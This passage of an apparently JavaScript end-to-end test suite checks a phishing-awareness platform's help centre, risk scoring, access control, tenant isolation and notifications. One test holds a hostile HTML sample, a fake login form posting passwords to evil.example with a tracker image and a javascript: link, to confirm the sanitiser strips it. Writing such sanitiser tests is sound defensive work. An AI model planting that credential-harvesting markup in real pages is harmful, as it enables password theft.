  const { status: unknownSlugStatus } = await api(`/public/knowledge-base?org=not-a-real-org-${stamp}`);
  assert(unknownSlugStatus === 404, 'an unknown organization slug resolves to 404, not an empty list or a crash');

  // --- integration point: the public simulation view exposes organizationSlug for the "learn more" link ---
  const { body: employee } = await api('/employees', { method: 'POST', body: JSON.stringify({ email: `kb-sim-${stamp}@example.com`, firstName: 'Kb', lastName: 'Sim' }) }, orgA.accessToken);
  const { body: scenarios } = await api('/scenarios', {}, orgA.accessToken);
  const { body: simCampaign } = await api(
    '/campaigns',
    { method: 'POST', body: JSON.stringify({ name: `KB sim ${stamp}`, objective: 'REDUCE_CLICKS', scenarioId: scenarios[0]?.id, employeeIds: [employee.id] }) },
    orgA.accessToken,
  );
  const { body: simLaunch } = await api(`/campaigns/${simCampaign.id}/launch`, { method: 'POST' }, orgA.accessToken);
  const simToken = simLaunch._devTrackingUrls[0].trackingUrl.split('/t/')[1];
  const { body: simView } = await api(`/public/simulation/${simToken}`);
  assert(simView.organizationSlug === orgAProfile.slug, "the post-simulation page's payload carries the org slug needed to link to /learn/:orgSlug");

  // --- help centre: versioned articles, reading order, readable links, clean 404, "utile ?", support ---
  const { body: helpOrdered } = await api('/help-center', {}, orgA.accessToken);
  assert(helpOrdered[0]?.slug === 'demarrer-avec-humely' && helpOrdered.filter((a) => a.slug).length >= 12, `the repository's articles are published, "Démarrer" first (got ${helpOrdered[0]?.slug})`);
  assert(helpOrdered.every((a) => !('organizationId' in a) && !('createdBy' in a) && !('audience' in a)), 'the help centre sends no internal field');
  const bySlug = await api('/help-center/premiere-campagne', {}, orgA.accessToken);
  assert(bySlug.status === 200 && bySlug.body.slug === 'premiere-campagne' && bySlug.body.myFeedback === null && bySlug.body.updatedAt, 'an article opens by its readable slug, with its update date');
  assert((await api('/help-center/not a uuid!', {}, orgA.accessToken)).status === 404 && (await api('/help-center/no-such-article', {}, orgA.accessToken)).status === 404, 'a malformed or unknown article is a 404, never a 500');
  assert((await api('/help-center/premiere-campagne/feedback', { method: 'POST', body: JSON.stringify({ helpful: 'yes' }) }, orgA.accessToken)).status === 400, '"utile ?" takes a yes or a no, nothing else');
  await api('/help-center/premiere-campagne/feedback', { method: 'POST', body: JSON.stringify({ helpful: true }) }, orgA.accessToken);
  await api('/help-center/premiere-campagne/feedback', { method: 'POST', body: JSON.stringify({ helpful: false }) }, orgA.accessToken);
  assert((await api('/help-center/premiere-campagne', {}, orgA.accessToken)).body.myFeedback === false, 'one answer per person, which they can change');
  const managed = helpOrdered.find((a) => a.slug === 'premiere-campagne');
  const editManaged = await api(`/admin/knowledge-base/${managed.id}`, { method: 'PATCH', body: JSON.stringify({ audience: 'ADMIN', title: 'Changed', category: 'Prise en main', body: '<p>x</p>' }) }, platformAdmin.accessToken);
  assert(editManaged.status === 409 && (await api(`/admin/knowledge-base/${managed.id}`, { method: 'DELETE' }, platformAdmin.accessToken)).status === 409, 'a repository article cannot be edited or deleted from the admin UI (the boot sync would undo it)');
  assert((await api('/admin/knowledge-base', { method: 'POST', body: JSON.stringify({ audience: 'ADMIN', title: `Bad category ${stamp}`, category: 'Inventée', body: '<p>x</p>' }) }, platformAdmin.accessToken)).status === 400, 'a help article must use one of the help centre categories');
  assert((await api('/help-center/support', { method: 'POST', body: JSON.stringify({ message: 'court' }) }, orgA.accessToken)).status === 400, 'a support request needs a real message');
  assert((await api('/help-center/support', { method: 'POST', body: JSON.stringify({ message: 'Je ne trouve pas comment importer mes collaborateurs.', article: 'importer-collaborateurs', email: 'spoof@example.com' }) }, orgA.accessToken)).status === 400, 'the sender cannot be typed: no other field is accepted');
  assert((await api('/help-center/support', { method: 'POST', body: JSON.stringify({ message: 'Je ne trouve pas comment importer mes collaborateurs.', article: 'importer-collaborateurs' }) }, orgA.accessToken)).status === 200, 'a member asks the Humely team for help from the help centre');
  assert((await api('/help-center/support', { method: 'POST', body: JSON.stringify({ message: 'Sans session, rien ne part.' }) })).status === 401, 'asking for help requires being signed in');

  // --- article bodies go through the documentation sanitiser, never the phishing-template one (forms, inputs, remote images) ---
  const hostile = '<p>Reconnectez-vous :</p><form action="https://evil.example/steal"><input name="password" type="password"><button>OK</button></form><img src="https://tracker.example/p.gif"><a href="javascript:alert(1)">x</a><a href="https://learn.microsoft.com/fr-fr/">guide</a>';
  const { body: tenantHostile } = await api('/knowledge-base', { method: 'POST', body: JSON.stringify({ title: `Hostile ${stamp}`, category: 'Bases', body: hostile }) }, orgA.accessToken);
  const strippedEverything = (html) => typeof html === 'string' && !/<form|<input|<button|<img|evil\.example|tracker\.example|javascript:/i.test(html) && html.includes('Reconnectez-vous');
  assert(strippedEverything(tenantHostile?.body), 'an organisation article cannot carry a form, a field, a remote image or a javascript: link (it is published on the public /learn page)');
  assert(/href="https:\/\/learn\.microsoft\.com\/fr-fr\/" target="_blank" rel="noopener noreferrer"/.test(tenantHostile?.body ?? ''), 'an external link in an article opens in a new tab, without access to the opener');
  const { body: publicHostile } = await api(`/public/knowledge-base/${tenantHostile?.id}?org=${orgAProfile.slug}`);
  assert(strippedEverything(publicHostile?.body), 'the public library serves the sanitised body');
  await api(`/knowledge-base/${tenantHostile?.id}`, { method: 'DELETE' }, orgA.accessToken);
  assert((await api('/knowledge-base/not-a-uuid', {}, orgA.accessToken)).status === 404, 'a malformed employee-library article id is 404, not a server error');
  assert((await api(`/public/knowledge-base/not-a-uuid?org=${orgAProfile.slug}`)).status === 404, '...on the public library too');

  // --- the help centre list carries every body (client-side full-text search): fine at today's volume, flagged when it grows ---
  const helpListResponse = await fetch(`${API_URL}/help-center`, { headers: { Authorization: `Bearer ${orgA.accessToken}` } });
  const helpListBytes = (await helpListResponse.text()).length;
  assert(helpListBytes < 250_000, `the help centre list stays under 250 KB (${Math.round(helpListBytes / 1024)} KB) — above, search server-side and stop sending the bodies (docs/features/help-center.md)`);

  // --- this test leaves nothing global behind: every organisation of the environment would otherwise see it ---
  assert((await api(`/admin/knowledge-base/${globalHelpArticle.id}`, { method: 'DELETE' }, platformAdmin.accessToken)).status === 200 && (await api(`/admin/knowledge-base/${globalEmployeeArticle.id}`, { method: 'DELETE' }, platformAdmin.accessToken)).status === 200, 'the global articles this test created are deleted');
}

async function testHumanRisk(orgA, orgB) {
  console.log('\nHuman Risk Management: scoring, explainability, closed loop, multi-tenant isolation, RBAC, idempotency');
  const stamp = Date.now();
  const platformAdmin = await adminLogin();
  const { body: orgAProfile } = await api('/organizations/me', {}, orgA.accessToken);

  const recalc = async (token) => {
    let res = await api('/risk/recalculate', { method: 'POST' }, token);
    if (res.status === 429) {
      await new Promise((resolve) => setTimeout(resolve, 61_000));
      res = await api('/risk/recalculate', { method: 'POST' }, token);
    }
    return res;
  };
  const waitFor = async (fn, attempts = 30) => {
    for (let i = 0; i < attempts; i += 1) {
      const value = await fn();
      if (value) return value;
      await new Promise((resolve) => setTimeout(resolve, 1000));
    }
    return null;
  };

  // --- an org with no simulation at all never gets a fake score ---
  const { body: emptyOverview } = await api('/risk/overview?period=90d', {}, orgB.accessToken);
  assert(emptyOverview.state === 'NO_DATA' || emptyOverview.hero?.score === null || emptyOverview.hero === null, 'an organisation with no simulation has NO_DATA (not a score of 0)');

  // --- drive real behaviour: one person clicks, one reports, one is never tested ---
  const mk = async (label) => (await api('/employees', { method: 'POST', body: JSON.stringify({ email: `hrm-${label}-${stamp}@example.com`, firstName: `Hrm${label}`, lastName: 'Test' }) }, orgA.accessToken)).body;
  const clicker = await mk('click');
  const reporter = await mk('report');
  const untested = await mk('none');
  // A third person who receives the simulation and does nothing: with the clicker and the reporter, three measured people — enough for a threshold of 3 on a fresh organisation.
  const quiet = await mk('quiet');
  const { body: scenarios } = await api('/scenarios', {}, orgA.accessToken);
  const { body: campaign } = await api('/campaigns', { method: 'POST', body: JSON.stringify({ name: `HRM ${stamp}`, objective: 'REDUCE_CLICKS', scenarioId: scenarios[0]?.id, employeeIds: [clicker.id, reporter.id, quiet.id] }) }, orgA.accessToken);
  const { body: launch } = await api(`/campaigns/${campaign.id}/launch`, { method: 'POST' }, orgA.accessToken);
  const tokens = Object.fromEntries(launch._devTrackingUrls.map((u) => [u.recipientId, u.trackingUrl]));
  const { body: recipients } = await api(`/campaigns/${campaign.id}/report/recipients`, {}, orgA.accessToken);
  const urls = launch._devTrackingUrls.map((u) => u.trackingUrl);
  // Which URL belongs to whom: match through the recipient list of the launch response order (employeeIds order).
  const urlOf = (employeeId) => launch._devTrackingUrls.find((u) => u.recipientId === recipients.items.find((r) => r.employeeId === employeeId)?.recipientId)?.trackingUrl;
  const clickerUrl = urlOf(clicker.id) ?? urls[0];
  const reporterUrl = urlOf(reporter.id) ?? urls[1];
  const completed = await waitFor(async () => (await api(`/campaigns/${campaign.id}`, {}, orgA.accessToken)).body.status === 'COMPLETED');
  assert(Boolean(completed), 'HRM test campaign completes');
  void tokens;

  // Replay the clicks many times: the score must not inflate with raw event volume.
  for (let i = 0; i < 5; i += 1) await fetch(clickerUrl, { redirect: 'manual' });
  await api(`/public/simulation/${reporterUrl.split('/t/')[1]}/report`, { method: 'POST' });

  // --- automatic trigger: completing a campaign enqueues a (debounced) risk job ---
  const autoRun = await waitFor(async () => {
    const { body } = await api(`/admin/risk/runs?organizationId=${orgAProfile.id}`, {}, platformAdmin.accessToken);
    return Array.isArray(body) && body.some((r) => ['CAMPAIGN_COMPLETED', 'REPORT'].includes(r.trigger) && r.status !== 'RUNNING');
  }, 45);
  assert(Boolean(autoRun), 'completing a campaign / reporting automatically triggers an asynchronous risk calculation (no HRM work in the HTTP request)');

  await createMember({ firstName: 'Risk', lastName: 'Analyst', email: `hrm-analyst-${stamp}@example.com`, password: 'Password123!', role: 'ANALYST', permissionRevokes: [] }, orgA.accessToken);
  const analyst = await login(`hrm-analyst-${stamp}@example.com`, 'Password123!');
  // Asserted before the OWNER's recalculations: the route is throttled (3/min/IP) and a 429 would mask the 403.
  assert((await api('/risk/recalculate', { method: 'POST' }, analyst.accessToken)).status === 403, 'ANALYST cannot trigger a recalculation');

  const first = await recalc(orgA.accessToken);
  assert(first.status === 200 || first.status === 201, 'an OWNER can request a recalculation (accepted, asynchronous)');
  const clickerProfile = await waitFor(async () => {
    const { body } = await api(`/risk/employees/${clicker.id}`, {}, orgA.accessToken);
    return body.current?.score !== null && body.current?.score !== undefined ? body : null;
  });
  const reporterProfile = await waitFor(async () => {
    const { body } = await api(`/risk/employees/${reporter.id}`, {}, orgA.accessToken);
    return body.current?.score !== null && body.current?.score !== undefined ? body : null;
  });
  assert(Boolean(clickerProfile && reporterProfile), 'a snapshot exists for both tested employees after the calculation job');

  // --- a single observation is a moderate, low-confidence reading — never "very high risk" ---
  const c = clickerProfile.current;
  assert(Number.isInteger(c.score) && c.score >= 0 && c.score <= 100, 'the score is an integer in 0..100 (no false precision)');
  assert(c.score < 60 && c.riskLevel !== 'VERY_HIGH' && c.riskLevel !== 'HIGH', `one click on one simulation is not "high risk" (got ${c.score} ${c.riskLevel})`);
  assert(c.dataState === 'LOW_CONFIDENCE' && c.confidence < 40, `one observation yields LOW_CONFIDENCE (got ${c.dataState}/${c.confidence})`);
  assert(reporterProfile.current.score < c.score, 'a person who reported scores lower risk than a person who clicked');
  assert(clickerProfile.allFactors.length > 0 && clickerProfile.riskDrivers.length > 0, 'the score is explainable: risk drivers are returned');
  assert(Array.isArray(clickerProfile.recommendations) && clickerProfile.recommendations.every((r) => r.title && r.reason && r.expectedOutcome), 'per-person recommendations, when any, are explainable (a single click legitimately triggers none — no over-reaction)');
  assert(clickerProfile.timeline.some((t) => t.kind === 'CLICKED'), 'the timeline shows the observed behaviour');
  assert(!JSON.stringify(clickerProfile).toLowerCase().includes('password'), 'no secret/password material anywhere in the risk profile');
  assert(clickerProfile.model.name.includes('HRM'), 'the model version is exposed');

  // --- unmeasured person: NO_DATA, no score ---
  const { body: untestedProfile } = await api(`/risk/employees/${untested.id}`, {}, orgA.accessToken);
  assert(untestedProfile.state === 'NO_DATA' && (untestedProfile.current === null || untestedProfile.current.score === null), 'an employee never tested is NO_DATA (score null, not 0)');

  // --- organisation overview: single aggregated payload (the organisation is itself under the confidentiality threshold) ---
  // Fewer measured people than the threshold: NOTHING collective is returned, for anybody — not a score, not a curve, not a count per level.
  const defaultThreshold = (await api('/settings/privacy', {}, orgA.accessToken)).body.minGroupSize;
  await api('/settings/privacy', { method: 'PUT', body: JSON.stringify({ minGroupSize: 50 }) }, orgA.accessToken);
  const { body: hidden } = await api('/risk/overview?period=90d', {}, orgA.accessToken);
  assert(hidden.suppressed === true && hidden.suppressedReason === 'TOO_FEW' && hidden.maturity === null && hidden.hero === null && hidden.behaviors === null && hidden.series.length === 0 && hidden.distribution === null && /Données insuffisantes/.test(hidden.executiveSummary), 'below the threshold the organisation shows « Données insuffisantes » and no figure at all (owner included)');
  assert(!JSON.stringify(hidden).includes(clicker.id), 'a suppressed overview carries nobody');
  const hiddenCsv = await (await fetch(`${API_URL}/risk/export.csv?period=90d`, { headers: { Authorization: `Bearer ${orgA.accessToken}` } })).text();
  assert(/Données insuffisantes/.test(hiddenCsv) && !/Maturité \(\/100\)/.test(hiddenCsv), 'the direction report of a suppressed organisation says so and carries no figure');
  await api('/settings/privacy', { method: 'PUT', body: JSON.stringify({ minGroupSize: 3 }) }, orgA.accessToken);
  // The aggregate is written after the people's snapshots, by the same job: wait for it instead of reading in between.
  const overview = (await waitFor(async () => { const { body } = await api('/risk/overview?period=90d', {}, orgA.accessToken); return body.maturity ? body : null; }, 40_000)) ?? (await api('/risk/overview?period=90d', {}, orgA.accessToken)).body;
  assert(overview.schema === 2 && overview.suppressed === false && overview.maturity && Number.isInteger(overview.maturity.value) && overview.maturity.value === 100 - overview.hero.score && Array.isArray(overview.series), 'with enough measured people the overview returns the maturity (= 100 − risk index) and the series in one call');
  assert(overview.behaviors.length === 4 && overview.behaviors.map((b) => b.key).join() === 'recognize,credentials,report,learn' && overview.coverage && !('attentionEmployees' in overview) && !('kpis' in overview && overview.kpis), 'four behaviours, one coverage block, and no list of people in the aggregate payload');
  assert(overview.individualAccess === true, 'an OWNER is flagged as allowed to see individual data');
  assert(typeof overview.executiveSummary === 'string' && overview.executiveSummary.length > 20, 'an executive summary generated from real numbers is returned');
  assert(overview.recommendations.length > 0 && overview.recommendations.every((r) => r.title && r.description && r.reason && r.expectedOutcome && r.action?.href), 'organisation recommendations are explainable (title, reason, expected outcome, action)');
  assert(overview.model.version === 'HRM_V1', 'the calculation version is HRM_V1');
  // A level held by fewer people than the threshold is not counted (null): « 1 person at the highest level » would be that person.
  const shown = Object.values(overview.distribution.counts).filter((n) => n !== null);
  assert(shown.length > 0 && Object.values(overview.distribution.counts).every((n) => n === null || n === 0 || n >= 3 || n === overview.distribution.counts.unmeasured), 'the distribution never shows a level held by fewer people than the threshold');

  // --- filters / pagination on the employee table ---
  const { body: list } = await api(`/risk/employees?search=Hrmclick&limit=5`, {}, orgA.accessToken);
  assert(list.items.length === 1 && list.items[0].employeeId === clicker.id, 'the employee table supports search');
  const { body: unmeasuredList } = await api('/risk/employees?level=UNMEASURED&limit=100', {}, orgA.accessToken);
  assert(unmeasuredList.items.some((i) => i.employeeId === untested.id && i.score === null), 'the UNMEASURED filter lists people with no score');
  const { status: badGroupStatus } = await api('/risk/employees?groupId=00000000-0000-0000-0000-00000000dead', {}, orgA.accessToken);
  assert(badGroupStatus === 404, 'filtering on a group that does not exist in the tenant is a 404');

  // --- idempotency + concurrency: several recalculations never duplicate or corrupt snapshots ---
  const before = clickerProfile.current.score;
  const parallel = await Promise.all([recalc(orgA.accessToken), recalc(orgA.accessToken)]);
  assert(parallel.some((r) => r.status === 200 || r.status === 201) && parallel.every((r) => [200, 201, 429].includes(r.status)), 'concurrent recalculation requests are accepted or throttled, never an error');
  await new Promise((resolve) => setTimeout(resolve, 6000));
  const { body: afterProfile } = await api(`/risk/employees/${clicker.id}`, {}, orgA.accessToken);
  assert(afterProfile.current.score === before, 'recalculating without new data yields the same score (deterministic)');
  const today = afterProfile.history.filter((h) => h.date === afterProfile.calculatedOn);
  assert(today.length === 1, 'exactly one snapshot per employee per day (idempotent upsert)');
  const { body: runs } = await api(`/admin/risk/runs?organizationId=${orgAProfile.id}`, {}, platformAdmin.accessToken);
  assert(runs.length > 0 && runs.every((r) => r.status !== 'FAILED'), 'no calculation run failed; runs are journalled with counters');
  assert(runs.some((r) => r.status === 'SUCCESS' && r.employeesProcessed > 0), 'a successful run records how many employees were processed');

  // --- multi-tenant isolation / IDOR ---
  assert((await api(`/risk/employees/${clicker.id}`, {}, orgB.accessToken)).status === 404, "org B cannot read org A's employee risk profile (404)");
  const { body: orgAGroup } = await api('/groups', { method: 'POST', body: JSON.stringify({ name: `HRM group ${stamp}` }) }, orgA.accessToken);
  assert((await api(`/risk/groups/${orgAGroup.id}`, {}, orgB.accessToken)).status === 404, "org B cannot read org A's group risk (404)");
  assert((await api(`/risk/overview?groupId=${orgAGroup.id}`, {}, orgB.accessToken)).status === 404, "org B cannot scope its overview to org A's group");
  const { body: orgBOverview } = await api('/risk/overview?period=90d', {}, orgB.accessToken);
  assert(!JSON.stringify(orgBOverview).includes(clicker.id) && !JSON.stringify(orgBOverview).includes(`Hrmclick`), "org B's dashboard never contains org A's people");
  const { body: orgBRecs } = await api('/risk/recommendations', {}, orgB.accessToken);
  const { body: orgARecs } = await api('/risk/recommendations', {}, orgA.accessToken);
  assert(!orgBRecs.some((r) => orgARecs.some((a) => a.id === r.id)), "org A's recommendations never appear in org B");

  // --- RBAC & redaction ---
  const { status: analystOverviewStatus, body: analystOverview } = await api('/risk/overview?period=90d', {}, analyst.accessToken);
  assert(analystOverviewStatus === 200 && analystOverview.individualAccess === false && !('attentionEmployees' in analystOverview) && !JSON.stringify(analystOverview).includes(clicker.id), 'ANALYST (risk.view) sees aggregates but no individual data (none in the payload at all)');
  assert((await api('/risk/employees', {}, analyst.accessToken)).status === 403, 'ANALYST cannot list individual risk scores');
  assert((await api(`/risk/employees/${clicker.id}`, {}, analyst.accessToken)).status === 403, 'ANALYST cannot open an individual profile');
  await createMember({ firstName: 'No', lastName: 'Risk', email: `hrm-norisk-${stamp}@example.com`, password: 'Password123!', role: 'ANALYST', permissionRevokes: ['risk.view'] }, orgA.accessToken);
  const noRisk = await login(`hrm-norisk-${stamp}@example.com`, 'Password123!');
  assert((await api('/risk/overview', {}, noRisk.accessToken)).status === 403, 'with risk.view revoked the whole risk API is denied');

  // --- the client can never set or influence a score ---
  assert((await api(`/risk/employees/${clicker.id}`, { method: 'PATCH', body: JSON.stringify({ score: 1 }) }, orgA.accessToken)).status === 404, 'there is no write route for scores');
  assert((await api('/admin/risk/backfill', { method: 'POST', body: JSON.stringify({ organizationId: orgAProfile.id, score: 1 }) }, platformAdmin.accessToken)).status === 400, 'unknown fields (e.g. score) are rejected outright');
  assert((await api('/admin/risk/backfill', { method: 'POST', body: JSON.stringify({}) }, orgA.accessToken)).status === 403, 'a tenant OWNER cannot run the platform backfill');

  // --- model transparency ---
  const { body: model } = await api('/risk/model', {}, orgA.accessToken);
  assert(model.version === 'HRM_V1' && model.principles.length >= 6 && model.behaviors.length === 4 && model.maturity.bands.length === 3 && !/attachment|socialEngineering/.test(JSON.stringify(model)), 'the model explanation (modal payload) is served from the live config: four behaviours, three maturity bands, no unfed dimension');

  // --- recommendation lifecycle ---
  const rec = overview.recommendations.find((r) => r.id);
  if (rec) {
    assert((await api(`/risk/recommendations/${rec.id}/dismiss`, { method: 'POST' }, orgB.accessToken)).status === 404, "org B cannot dismiss org A's recommendation");
    assert((await api(`/risk/recommendations/${rec.id}/dismiss`, { method: 'POST' }, orgA.accessToken)).status < 300, 'an OWNER can dismiss a recommendation');
    assert((await api(`/risk/recommendations/${rec.id}/dismiss`, { method: 'POST' }, orgA.accessToken)).status === 404, 'a dismissed recommendation cannot be dismissed twice');
  }

  // --- backfill is idempotent and tenant-scoped ---
  const backfill = await api('/admin/risk/backfill', { method: 'POST', body: JSON.stringify({ organizationId: orgAProfile.id }) }, platformAdmin.accessToken);
  assert(backfill.status < 300 && backfill.body.started === true, 'platform admin can start an idempotent backfill');

  // --- RGPD: erasing an employee erases their risk data ---
  const { status: eraseStatus } = await api(`/employees/${reporter.id}/erase`, { method: 'POST' }, orgA.accessToken);
  assert(eraseStatus < 300, 'employee data erasure succeeds');
  assert((await api(`/risk/employees/${reporter.id}`, {}, orgA.accessToken)).status === 404, 'an erased employee has no risk profile anymore');

  // --- non-regression: existing dashboard/reports still work alongside the new engine ---
  // 7d on purpose: the security-matrix test relies on the 30d cache entry being cold for org A.
  assert((await api('/dashboard?period=7d', {}, orgA.accessToken)).status === 200, 'the existing dashboard is unaffected');
  assert((await api('/reports/overview?period=90d', {}, orgA.accessToken)).status === 200, 'the existing reports are unaffected');

  // --- Action Center, combinations, What-if simulator ---
  const center = (await api('/risk/action-center', {}, orgA.accessToken)).body;
  assert(Array.isArray(center.items) && center.items.length > 0 && center.population >= 3, 'the Action Center lists prioritised actions for an organisation with data');
  assert(Object.values(center.bands).reduce((a, b) => a + b, 0) === center.items.length && center.items.every((i) => ['CRITICAL', 'HIGH', 'MEDIUM', 'LOW'].includes(i.priority.band) && i.priority.score >= 0 && i.priority.score <= 100), 'every action has a priority band and a bounded score, and the band counts add up');
  assert(center.items.every((a, i, all) => i === 0 || all[i - 1].priority.score >= a.priority.score), 'actions are sorted by priority');
  const noData = center.items.find((i) => i.code === 'NO_RECENT_DATA');
  assert(noData && noData.affected >= 1 && noData.reviewHref === '/risk/employees?rule=NO_RECENT_DATA' && noData.reason && noData.action.href, 'people never tested are an action, with a reason, a destination and a "review users" link');
  assert(!/hrm-\w+-\d+@example\.com|Hrm(click|report|none)|employeeId/i.test(JSON.stringify(center)), 'the Action Center carries no name, e-mail or employee id');
  const analystCenter = (await api('/risk/action-center', {}, analyst.accessToken)).body;
  assert(analystCenter.items.every((i) => i.reviewHref === null), 'without the individual-scores permission there is no "review users" link');
  assert((await api('/risk/action-center')).status === 401, 'the Action Center requires authentication');

  const behind = await api('/risk/employees?rule=NO_RECENT_DATA', {}, orgA.accessToken);
  assert(behind.body.items.some((e) => e.employeeId === untested.id) && !behind.body.items.some((e) => e.employeeId === clicker.id || e.employeeId === reporter.id), '"Review users" resolves the rule to exactly the people concerned (server-side)');
  assert((await api('/risk/employees?rule=nope', {}, orgA.accessToken)).body.items.length === 0 && (await api('/risk/employees?rule=DROP_TABLE_X', {}, orgA.accessToken)).body.items.length === 0, 'an unknown or malformed rule matches nobody (never "everybody")');
  assert((await api('/risk/employees?rule=NO_RECENT_DATA', {}, analyst.accessToken)).status === 403, 'the people behind a rule need the individual-scores permission');
  assert(!(await api('/risk/employees?rule=NO_RECENT_DATA', {}, orgB.accessToken)).body.items.some((e) => e.employeeId === untested.id), 'organisation B cannot resolve a rule to organisation A\'s people');
  const centerB = (await api('/risk/action-center', {}, orgB.accessToken)).body;
  assert(centerB.population !== center.population || centerB.items.length === 0, 'organisation B\'s Action Center is its own (not A\'s)');

  const profileNow = (await api(`/risk/employees/${clicker.id}`, {}, orgA.accessToken)).body;
  assert(Array.isArray(profileNow.combinations) && Array.isArray(profileNow.movements), 'the individual profile carries combinations and score movements');
  assert(profileNow.combinations.some((c) => c.code === 'NO_REMEDIATION_AFTER_FAILURE' && c.why), 'a recent interaction with no training since is flagged, with its numbers');
  const modelDoc = (await api('/risk/model', {}, orgA.accessToken)).body;
  assert(modelDoc.insights.combinations.length === 3 && modelDoc.insights.combinations.every((c) => c.justification && c.limit) && modelDoc.insights.priority.bands.length === 4, 'the model explanation documents every combination and the priority formula');

  // --- Mon Cyber Health: now a section of "Mon espace" (the standalone /health/:token page was folded into it) ---
  const healthLeagueToken = clickerUrl.split('/t/')[1];
  const healthPortalToken = (await api(`/public/league/${healthLeagueToken}/portal-link`, { method: 'POST' })).body._devPath.replace('/mon-espace/', '');
  const healthView = await api(`/public/portal/${healthPortalToken}`);
  const health = healthView.body.health;
  assert(healthView.status === 200 && healthView.body.cyberHealthEnabled === true && health && ['EARLY', 'CONSOLIDATE', 'PROGRESSING', 'SOLID'].includes(health.stage), `the personal Cyber Health section opens in "Mon espace" with the link alone (stage ${health?.stage})`);
  assert(!/"score"|riskLevel|dimensions|confidence|employeeId|organizationId|"email"|priority|percentile|ranking|classement/i.test(JSON.stringify(health)), 'it carries no score, level, dimension, confidence, id, e-mail or comparison');
  assert(Number.isInteger(health.step) && health.step >= 0 && health.step <= 3 && health.trajectory !== 'DETERIORATING' && !JSON.stringify(healthView.body).includes('DETERIORATING') && typeof healthView.body.nextBestAction?.title === 'string', 'it shows a position on the track (never a score) and a next step, and never announces a worsening');
  assert((await api('/public/portal/not-a-real-token')).status === 410, 'an unknown link gets 410');
  await api('/settings/gamification', { method: 'PUT', body: JSON.stringify({ cyberHealth: false }) }, orgA.accessToken);
  const healthOff = (await api(`/public/portal/${healthPortalToken}`)).body;
  assert(healthOff.health === null && healthOff.cyberHealthEnabled === false, 'the organisation can switch the personal section off');
  await api('/settings/gamification', { method: 'PUT', body: JSON.stringify({ cyberHealth: true }) }, orgA.accessToken);
  assert((await api(`/public/portal/${healthPortalToken}`)).body.health !== null, 'and back on');

  // The « Et si… ? » simulator was removed: effects are only observed, after the fact.
  assert((await api('/risk/simulator', {}, orgA.accessToken)).status === 404 && (await api('/risk/simulate', { method: 'POST', body: JSON.stringify({}) }, orgA.accessToken)).status === 404, 'the simulator routes no longer exist');
  assert(center.effects && center.effects.visible === false && typeof center.effects.method === 'string', 'effects are observed (cases, method, limits) and hidden until enough cases are measured');
  assert(center.dataQuality && !center.items.some((i) => i.code === 'EXPAND_MEASUREMENT'), 'the measurement coverage is a data-quality block, not an item of the priority ranking');

  // --- governance: every nominative consultation is audited; exports are aggregate and audited ---
  const auditActions = async () => (await api('/audit-log?limit=100', {}, orgA.accessToken)).body.items;
  const logs = await auditActions();
  const names = JSON.stringify(logs);
  assert(/RISK_INDIVIDUAL_LIST_VIEWED/.test(names) && /RISK_INDIVIDUAL_SCORE_VIEWED/.test(names), 'listing people and opening a profile are written to the audit log');
  const consultedEntries = logs.filter((e) => /^(RISK_|EXPOSURE_)/.test(String(e.action)));
  assert(consultedEntries.length > 0 && !consultedEntries.some((e) => /@example\.com|Hrm(click|report|none)/.test(JSON.stringify({ metadata: e.metadata, details: e.details, resourceId: e.resourceId }))), 'the risk audit entries store no e-mail or name of the people consulted');
  await api(`/settings/privacy`, { method: 'PUT', body: JSON.stringify({ minGroupSize: defaultThreshold }) }, orgA.accessToken);

}

async function testNotifications(orgA, orgB) {
  console.log('\nNotifications: campaign completed, real phishing report, program approval, tenant isolation, read state');
  const stamp = Date.now();

  // --- 1) campaign completed notifies its creator ---
  const { body: employee } = await api('/employees', { method: 'POST', body: JSON.stringify({ email: `notif-camp-${stamp}@example.com`, firstName: 'Notif', lastName: 'Camp' }) }, orgA.accessToken);
  const { body: scenarios } = await api('/scenarios', {}, orgA.accessToken);
  const { body: campaign } = await api(
    '/campaigns',
    { method: 'POST', body: JSON.stringify({ name: `Notif campaign ${stamp}`, objective: 'REDUCE_CLICKS', scenarioId: scenarios[0]?.id, employeeIds: [employee.id] }) },
    orgA.accessToken,
  );
  await api(`/campaigns/${campaign.id}/launch`, { method: 'POST' }, orgA.accessToken);

  let campaignStatus = null;
  for (let attempt = 0; attempt < 10; attempt += 1) {
    const { body } = await api(`/campaigns/${campaign.id}`, {}, orgA.accessToken);
    campaignStatus = body.status;
    if (campaignStatus === 'COMPLETED') break;
    await new Promise((resolve) => setTimeout(resolve, 500));
  }
  assert(campaignStatus === 'COMPLETED', 'campaign used for the notification test reaches COMPLETED');

  const { body: afterCampaignList } = await api('/notifications?limit=50', {}, orgA.accessToken);
  assert(!afterCampaignList.items.some((n) => n.title.includes(campaign.name)), 'a campaign whose SENDING just finished does not notify: its report is not final yet (CAMPAIGN_REPORT_READY follows the observation window)');

  // --- 2) a real (non-simulation) phishing report notifies everyone with reports.view (OWNER by default) ---
  const { body: reportEmployee } = await api('/employees', { method: 'POST', body: JSON.stringify({ email: `notif-report-${stamp}@example.com`, firstName: 'Notif', lastName: 'Report' }) }, orgA.accessToken);
  const orgAReportKey = await reportKeyOf(orgA.accessToken);
  await api('/report-button/report', { method: 'POST', body: JSON.stringify({ reportKey: orgAReportKey, reporterEmail: reportEmployee.email, subject: `Suspicious ${stamp}`, senderEmail: `attacker-${stamp}@evil.example`, source: 'OUTLOOK' }) });

  const { body: afterReportList } = await api('/notifications?limit=50', {}, orgA.accessToken);
  const reportNotification = afterReportList.items.find((n) => n.type === 'REAL_PHISHING_REPORT' && n.body?.includes(reportEmployee.email));
  assert(Boolean(reportNotification), 'a real phishing report notifies org A owner (holds reports.view by default)');
  assert(reportNotification.link === '/phishing-reports', 'the real-report notification links to the triage list');
  assert(reportNotification.severity === 'ACTION' && reportNotification.readAt === null && reportNotification.eventCount === 1 && !('metadata' in reportNotification), 'a real report is an ACTION notification, unread, alone, and carries no metadata');
  assert(reportNotification.title.includes(`Suspicious ${stamp}`), 'its title names the reported message');

  // --- the same message reported by a colleague joins it; the same person again changes nothing ---
  const { body: colleague } = await api('/employees', { method: 'POST', body: JSON.stringify({ email: `notif-report2-${stamp}@example.com`, firstName: 'Notif', lastName: 'Colleague' }) }, orgA.accessToken);
  await api('/report-button/report', { method: 'POST', body: JSON.stringify({ reportKey: orgAReportKey, reporterEmail: colleague.email, subject: `Suspicious ${stamp}`, senderEmail: `attacker-${stamp}@evil.example`, source: 'OUTLOOK' }) });
